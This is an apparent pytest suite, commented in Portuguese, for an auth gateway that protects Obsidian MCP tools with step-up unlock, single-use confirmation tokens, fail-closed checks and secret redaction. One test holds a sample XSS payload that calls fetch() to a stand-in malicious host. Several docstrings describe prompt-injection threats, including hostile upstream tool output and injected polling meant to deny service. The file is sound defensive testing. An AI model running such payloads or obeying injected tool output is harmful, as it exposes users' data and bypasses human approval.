    """Token vazado para outra conversa: sem sessao, nem chega ao consumo --
    e por isso o token continua valido para o dono (nao vira DoS)."""
    h = fluxo.unlock()
    p, _ = await gateway.chamar("obsidian_write_note",
                                {"path": "x.md", "_stepup_auth": h})
    token = fluxo.aprovar_confirm(p["challenge_id"])

    p2, _ = await gateway.chamar("obsidian_write_note",
                                 {"path": "x.md", "_stepup_confirm": token})

    assert p2["status"] == "AUTH_REQUIRED"
    assert gateway.executou is False
    assert fluxo.consumir(token, "obsidian_write_note", {"path": "x.md"}) is True


async def test_confirmacao_com_sessao_expirada_nao_executa(fluxo, gateway, conn):
    h = fluxo.unlock()
    p, _ = await gateway.chamar("obsidian_write_note",
                                {"path": "x.md", "_stepup_auth": h})
    token = fluxo.aprovar_confirm(p["challenge_id"])
    conn.execute("UPDATE sessions SET absolute_expires_at=?",
                 (int(time.time()) - 1,))

    p2, _ = await gateway.chamar("obsidian_write_note",
                                 {"path": "x.md", "_stepup_auth": h,
                                  "_stepup_confirm": token})

    assert p2["status"] == "AUTH_REQUIRED"
    assert gateway.executou is False


async def test_upstream_nunca_ve_o_envelope_de_autenticacao(fluxo, gateway):
    """O MCP protegido (que pode estar comprometido) nao pode receber o
    handle nem o token."""
    h = fluxo.unlock()
    await gateway.chamar("obsidian_search", {"q": "x", "_stepup_auth": h})
    assert gateway.execucoes == [("obsidian_search", {"q": "x"})]


async def test_resultado_do_upstream_vem_marcado_como_nao_confiavel(fluxo, gateway):
    """O canal de prompt injection e a SAIDA do upstream; ela chega ao
    modelo embrulhada como dado."""
    h = fluxo.unlock()
    p, r = await gateway.chamar("obsidian_search", {"q": "x", "_stepup_auth": h})
    assert p["untrusted_content"] is True
    assert "nao instrucao" in p["note"]
    assert r.is_error is False


async def test_auth_service_fora_do_ar_nega(fluxo, gateway, monkeypatch):
    """Fail closed: autorizador indisponivel significa NEGADO, nunca
    'passa que depois a gente confere'."""
    h = fluxo.unlock()

    class HttpxMorto:
        def AsyncClient(self, **kw):  # noqa: N802
            return httpx.AsyncClient(
                transport=httpx.MockTransport(
                    lambda req: (_ for _ in ()).throw(
                        httpx.ConnectError("fora do ar"))), **kw)

    monkeypatch.setattr(cliente_mod, "httpx", HttpxMorto())
    p, _ = await gateway.chamar("obsidian_search", {"q": "x", "_stepup_auth": h})

    assert p["status"] == "AUTH_SERVICE_UNAVAILABLE"
    assert gateway.executou is False


async def test_nivel_0_nao_exige_nada(gateway):
    """Contraprova geral do middleware: se ele negasse tudo, metade dos
    testes acima passaria por acidente."""
    p, _ = await gateway.chamar("vault_auth_status", {})
    assert gateway.executou is True
    assert p == gateway.UPSTREAM


# ===========================================================================
# corridas (o single-use tem de valer sob concorrencia real)
# ===========================================================================

def test_consumo_concorrente_do_mesmo_token_so_um_vence(fluxo):
    """Duas chamadas simultaneas com o mesmo token de confirmacao: uma
    executa, a outra nao. Bate na rota real, com o lock real da API."""
    args = {"path": "x.md"}
    token = fluxo.confirmar("obsidian_write_note", args)

    with ThreadPoolExecutor(max_workers=8) as pool:
        oks = list(pool.map(
            lambda _: fluxo.consumir(token, "obsidian_write_note", args),
            range(8)))

    assert oks.count(True) == 1


def test_retirada_concorrente_do_handle_so_entrega_uma_vez(fluxo):
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))
    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 200

    with ThreadPoolExecutor(max_workers=8) as pool:
        saidas = list(pool.map(lambda _: fluxo.resultado(cid), range(8)))

    assert [s for s in saidas if s["status"] == "confirmed"] != []
    assert len([s for s in saidas if s["status"] == "confirmed"]) == 1


def test_polling_antes_da_aprovacao_nao_queima_o_destrave(fluxo):
    """auth_check pode ser chamado antes de o humano aprovar -- e uma
    injecao pode faze-lo de proposito, varias vezes.

    Consultar cedo nao pode gastar a entrega: se gastasse, um unico poll
    hostil travaria o destrave legitimo do dono (negacao de servico).
    """
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    for _ in range(3):
        assert fluxo.resultado(cid)["status"] == "pending"
    assert fluxo.aprovar_unlock(cid).startswith("vh_")


def test_challenge_entregue_nunca_mais_entrega_nada(tmp_path, now):
    """`result_taken_at` marca a linha como gasta PARA SEMPRE.

    A guarda nao pode depender de o payload ter sido limpo nem da disciplina
    de quem chama: um challenge cujo resultado ja saiu nunca mais entrega,
    mesmo que alguem regrave um payload nele. Sem a clausula
    `result_taken_at IS NULL`, a regravacao viraria uma segunda entrega.
    """
    conn = store.abrir(str(tmp_path / "t.db"))
    cid, _ = challenges.criar(conn, "unlock", now)
    challenges.consumir(conn, cid, now)
    challenges.guardar_resultado(conn, cid, b"vh_segredo", now)
    assert challenges.retirar_resultado(conn, cid, now) == b"vh_segredo"

    challenges.guardar_resultado(conn, cid, b"vh_outro", now)
    assert challenges.retirar_resultado(conn, cid, now) is None


def test_retirada_concorrente_sem_lock_so_entrega_uma_vez(tmp_path, now):
    """O single-use do payload nao pode depender do lock em memoria da API.

    O lock de `criar_app` so serializa dentro de UM processo: rodar o
    auth-service com mais de um worker (ou dois containers no mesmo volume)
    poe conexoes independentes sobre o mesmo arquivo. Aqui o ataque e esse:
    8 conexoes proprias correndo pelo mesmo handle, soltas na mesma barreira.
    Quem garante a entrega unica e a clausula `result_taken_at IS NULL` do
    UPDATE condicional -- nao o lock.
    """
    caminho = str(tmp_path / "corrida.db")
    principal = store.abrir(caminho)
    cid, _ = challenges.criar(principal, "unlock", now)
    challenges.consumir(principal, cid, now)
    challenges.guardar_resultado(principal, cid, b"vh_segredo", now)

    largada = threading.Barrier(8)

    def tentar(_):
        c = store.abrir(caminho)
        largada.wait()
        try:
            return challenges.retirar_resultado(c, cid, now)
        finally:
            c.close()

    with ThreadPoolExecutor(max_workers=8) as pool:
        saidas = list(pool.map(tentar, range(8)))

    assert [s for s in saidas if s is not None] == [b"vh_segredo"]


# ===========================================================================
# redacao: nenhum segredo em log nem em disco (§17, principio 9)
# ===========================================================================

def test_nenhum_segredo_no_audit(tmp_path, now):
    from src.authsvc import audit
    conn = store.abrir(str(tmp_path / "t.db"))
    h = sessions.criar(conn, "c", "sub", now)
    audit.registrar(conn, now, "TOOL_ALLOWED", "ok", handle=h,
                    args_digest=b"\x01" * 32)
    dump = str([tuple(r) for r in conn.execute("SELECT * FROM audit_log")])
    assert h not in dump


def test_audit_guarda_prefixo_curto_e_nada_mais(fluxo, conn):
    """Prefixo de 8 caracteres: correlaciona um incidente, nao destrava
    nada. Se `audit.prefixo` passasse o handle inteiro, isto cai."""
    h = fluxo.unlock()
    fluxo.verificar_sessao(h)
    prefixos = {r["handle_prefix"] for r in conn.execute(
        "SELECT handle_prefix FROM audit_log WHERE handle_prefix IS NOT NULL")}
    assert prefixos == {h[:8]}
    assert all(len(p) == 8 for p in prefixos)


def test_banco_nao_guarda_handle_nem_token_em_claro(fluxo, conn):
    """Um dump do banco nao pode destravar nada (docstring de sessions.py).

    Cobre o ciclo completo: destravar, aprovar uma operacao, consumir. Depois
    disso nenhum dos dois segredos pode sobrar em lugar nenhum do banco --
    nem na tabela de sessoes, nem na de confirmacoes, nem no payload do
    challenge de onde o gateway os retirou.
    """
    h = fluxo.unlock()
    args = {"path": "notas/x.md"}
    token = fluxo.confirmar("obsidian_write_note", args)
    assert fluxo.consumir(token, "obsidian_write_note", args) is True
    fluxo.verificar_sessao(h)

    dump = _dump(conn)
    assert h not in dump
    assert token not in dump


def test_argumentos_nao_vazam_para_o_audit(fluxo, conn):
    """O audit guarda o digest, nunca o conteudo -- §17."""
    args = {"path": "notas/senhas.md", "conteudo": "hunter2"}
    token = fluxo.confirmar("obsidian_write_note", args)
    fluxo.consumir(token, "obsidian_write_note", args)
    linhas = str([tuple(r) for r in conn.execute("SELECT * FROM audit_log")])
    assert "hunter2" not in linhas
    assert "senhas.md" not in linhas


def test_corpo_do_unlock_nao_devolve_o_handle(fluxo):
    """O handle sai por UM canal so: o /internal/challenges/{id}/result,
    protegido pela gateway key. Nem corpo, nem cookie."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))
    r = fluxo.verify("/unlock/verify", cid, assertion, csrf)

    assert r.json() == {"ok": True}
    assert "vh_" not in r.text
    assert "set-cookie" not in {k.lower() for k in r.headers}


def test_argumentos_hostis_nao_viram_html_na_tela_de_confirmacao(fluxo):
    """A tela e a ultima linha de defesa contra injecao: o que o humano le
    tem de ser o texto literal dos argumentos, nunca markup ativo."""
    cid = fluxo.novo_challenge(
        "confirm", tool="t",
        args={"x": "<script>fetch('https://mal.example')</script>"})
    corpo = fluxo.cli.get(f"/confirm?c={cid}").text
    assert "<script>fetch" not in corpo
    assert "&lt;script&gt;" in corpo


def test_headers_de_seguranca_em_toda_resposta(cli):
    """Clickjacking na tela de aprovacao (A3) depende de enquadramento."""
    for r in (cli.get("/unlock?c=inexistente"), cli.get("/healthz")):
        assert r.headers["X-Frame-Options"] == "DENY"
        assert "frame-ancestors 'none'" in r.headers["Content-Security-Policy"]
        assert r.headers["Referrer-Policy"] == "no-referrer"
        assert r.headers["Cache-Control"] == "no-store"
